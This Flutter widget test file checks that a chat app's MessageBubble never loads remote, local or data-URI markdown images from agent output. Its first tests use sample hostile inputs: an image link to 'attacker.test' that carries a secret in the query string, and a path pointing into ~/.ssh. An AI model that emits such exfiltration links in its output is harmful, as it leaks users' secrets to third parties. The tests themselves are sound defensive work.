// Copyright 2026 Herik Colares (Olive Labs)
// SPDX-License-Identifier: Apache-2.0

import 'package:material_ui/material_ui.dart';
import 'package:flutter_test/flutter_test.dart';
import 'package:jun_client/src/features/chat/domain/entities/entities.dart';
import 'package:jun_client/src/features/chat/domain/tool_execution_step.dart';
import 'package:jun_client/src/features/chat/presentation/widgets/message_bubble.dart';

void main() {
  group('MessageBubble markdown images', () {
    Future<void> pumpAgent(WidgetTester tester, String content) {
      return tester.pumpWidget(
        MaterialApp(
          home: Scaffold(
            body: MessageBubble(
              message: Message(id: 'img', sender: 'AGENT', content: content),
            ),
          ),
        ),
      );
    }

    testWidgets(
      'never fetches a remote image, so model output cannot exfiltrate data through the URL',
      (tester) async {
        await pumpAgent(
          tester,
          'Here you go ![diagram](https://attacker.test/p.png?d=secret)',
        );

        expect(find.byType(Image), findsNothing);
        expect(find.textContaining('diagram'), findsOneWidget);
      },
    );

    testWidgets('never loads local files or data URIs as images', (
      tester,
    ) async {
      await pumpAgent(
        tester,
        '![key](/home/user/.ssh/id.png) ![dot](data:image/png;base64,iVBORw0KGgo=)',
      );

      expect(find.byType(Image), findsNothing);
      expect(find.textContaining('key'), findsOneWidget);
      expect(find.textContaining('dot'), findsOneWidget);
    });
  });

  group('MessageBubble Widget Tests', () {
    final userMessage = Message(
      id: 'u1',
      sender: 'USER',
      content: 'How does Clean Architecture work?',
    );

    final agentMessage = Message(
      id: 'a1',
      sender: 'AGENT',
      content: 'Clean Architecture enforces the Dependency Rule.',
    );

    final sampleToolSteps = [
      ToolExecutionStep(
        id: 't1',
        toolName: 'knowledge_search',
        arguments: '{"topic": "clean architecture"}',
        result: '{"summary": "Entities, Use Cases, Repositories"}',
        durationMs: 45,
        status: ToolExecutionStatus.success,
      ),
    ];

    testWidgets('renders user message content cleanly', (tester) async {
      await tester.pumpWidget(
        MaterialApp(
          home: Scaffold(body: MessageBubble(message: userMessage)),
        ),
      );

      expect(find.text('How does Clean Architecture work?'), findsOneWidget);
      expect(find.byIcon(Icons.person_outline), findsOneWidget);
    });

    testWidgets(
      'renders agent message content and secondary thoughts when available',
      (tester) async {
        await tester.pumpWidget(
          MaterialApp(
            home: Scaffold(
              body: MessageBubble(
                message: agentMessage,
                toolSteps: sampleToolSteps,
                showSecondaryThoughts: true,
              ),
            ),
          ),
        );

        expect(
          find.text('Clean Architecture enforces the Dependency Rule.'),
          findsOneWidget,
        );
        expect(find.byIcon(Icons.water_drop_outlined), findsOneWidget);
        expect(
          find.text('Secondary Thoughts & Tool Invocations'),
          findsOneWidget,
        );
      },
    );

    testWidgets(
      'hides secondary thoughts when showSecondaryThoughts is false',
      (tester) async {
        await tester.pumpWidget(
          MaterialApp(
            home: Scaffold(
              body: MessageBubble(
                message: agentMessage,
                toolSteps: sampleToolSteps,
                showSecondaryThoughts: false,
              ),
            ),
          ),
        );

        expect(
          find.text('Clean Architecture enforces the Dependency Rule.'),
          findsOneWidget,
        );
        expect(
          find.text('Secondary Thoughts & Tool Invocations'),
          findsNothing,
        );
      },
    );
  });
}
